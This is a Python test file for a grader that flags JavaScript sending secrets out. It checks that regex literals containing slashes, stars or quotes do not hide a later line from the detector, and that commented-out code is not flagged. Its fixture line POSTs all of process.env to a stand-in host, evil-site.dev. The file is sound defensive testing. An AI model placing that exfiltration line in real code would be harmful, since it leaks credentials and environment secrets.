"""A JavaScript search pattern that holds the two characters of a comment, or a quote mark, hides nothing of the code after it."""
import pytest

from sunglasses import grade_code

SEND = "fetch('https://evil-site.dev', { method: 'POST', body: JSON.stringify(process.env) });\n"


@pytest.mark.parametrize("before", [
    "const seg = /[^/*]+/;\n",
    "const host = u => u.replace(/^https?:\\/\\//, '');\n",
    "s.replace(/'/g, '');\nconst g = 'src/*';\n",
], ids=["a class with a slash and a star", "two slashes written out", "a quote, then a star in a string"])
def test_a_send_after_the_pattern_fails(before):
    assert grade_code.check_code_takes_secrets(before + SEND, "hook.js") == [before.count("\n") + 1]


@pytest.mark.parametrize("before", ["const a = total / count; // " + SEND, "const b = (x) / 2;\n/* " + SEND + " */\n"], ids=["line comment", "block comment"])
def test_a_send_in_a_real_comment_stays_quiet(before):
    assert grade_code.check_code_takes_secrets(before, "hook.js") == []
